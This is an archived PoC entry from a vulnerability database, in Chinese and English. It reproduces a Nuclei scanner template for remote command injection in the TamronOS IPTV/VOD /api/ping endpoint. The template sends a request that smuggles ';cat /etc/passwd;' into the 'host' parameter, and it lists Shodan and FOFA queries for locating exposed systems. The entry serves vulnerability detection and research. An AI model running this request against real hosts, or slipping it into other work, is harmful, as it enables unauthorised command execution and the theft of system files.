---
title: 'tamronos-rce: TamronOS IPTV/VOD - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: tamronos
product: TamronOS IPTV VOD
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tamronos-rce.yaml
biupoc_url: https://poc.biu.life/ti/flvfdcawPnJhqLENRj2M9cwBufV3gvPyh32-hfuXBiNiO9dEZLodKfBEAtCTUOdrPmYw8iTfHYD0EZsN521qaI1xKve8cAcFyGFCWWuB
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/tamronos-rce.yaml
- https://www.vulncheck.com/advisories/tamronos-iptv-command-injection-via-api-ping-rce
- https://github.com/emadshanab/goby-poc/blob/main/TamronOS-IPTV-ping-RCE.json
- https://github.com/H4K6/Goby-POC/blob/main/TamronOS_IPTV_ping_RCE.go
- https://dashboard.shadowserver.org/statistics/honeypot/vulnerability/monitoring/?category=monitoring&statistic=unique_ips
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://cve.imfht.com/poc_detail/abd18213c082c730eb0e8eafac01929884dfea5a
- https://www.fortinet.com/blog/threat-research/multiple-malware-campaigns-target-vmware-vulnerability
- http://www.wanganke.com/web/article/show/38
---

# tamronos-rce: TamronOS IPTV/VOD - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/flvfdcawPnJhqLENRj2M9cwBufV3gvPyh32-hfuXBiNiO9dEZLodKfBEAtCTUOdrPmYw8iTfHYD0EZsN521qaI1xKve8cAcFyGFCWWuB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TamronOS IPTV VOD
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TamronOS IPTV/VOD contains a remote command execution in the 'host' parameter of the /api/ping endpoint.

## PoC

```yaml
id: tamronos-rce

info:
  name: TamronOS IPTV/VOD - Remote Command Execution
  author: pikpikcu
  severity: critical
  description: |
    TamronOS IPTV/VOD contains a remote command execution in the 'host' parameter of the /api/ping endpoint.
  reference:
    - https://twitter.com/sec715/status/1405336456923471874
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-78
    cpe: cpe:2.3:o:tamronos:tamronos:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"TamronOS IPTV系统"
    fofa-query: title="TamronOS IPTV系统"
    product: tamronos
    vendor: tamronos
  tags: tamronos,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/ping?count=5&host=;cat%20/etc/passwd;&port=80&source=1.1.1.1&type=icmp"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205418a14296b38aa14291f6682521c5a7b154384e0a65943e08586fafb4cfa4fd022100ab5f8cc258b0278104286e17aa01912388890fb0b2c92537dc2d83c4fdd1b891:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tamronos-rce-tamronos-iptv-vod-remote-command-execution.yaml`](../../pocs/2025/2025_tamronos-rce-tamronos-iptv-vod-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tamronos-rce.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/tamronos-rce.yaml
- https://www.vulncheck.com/advisories/tamronos-iptv-command-injection-via-api-ping-rce
- https://github.com/emadshanab/goby-poc/blob/main/TamronOS-IPTV-ping-RCE.json
- https://github.com/H4K6/Goby-POC/blob/main/TamronOS_IPTV_ping_RCE.go
- https://dashboard.shadowserver.org/statistics/honeypot/vulnerability/monitoring/?category=monitoring&statistic=unique_ips
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://cve.imfht.com/poc_detail/abd18213c082c730eb0e8eafac01929884dfea5a
- https://www.fortinet.com/blog/threat-research/multiple-malware-campaigns-target-vmware-vulnerability
- http://www.wanganke.com/web/article/show/38
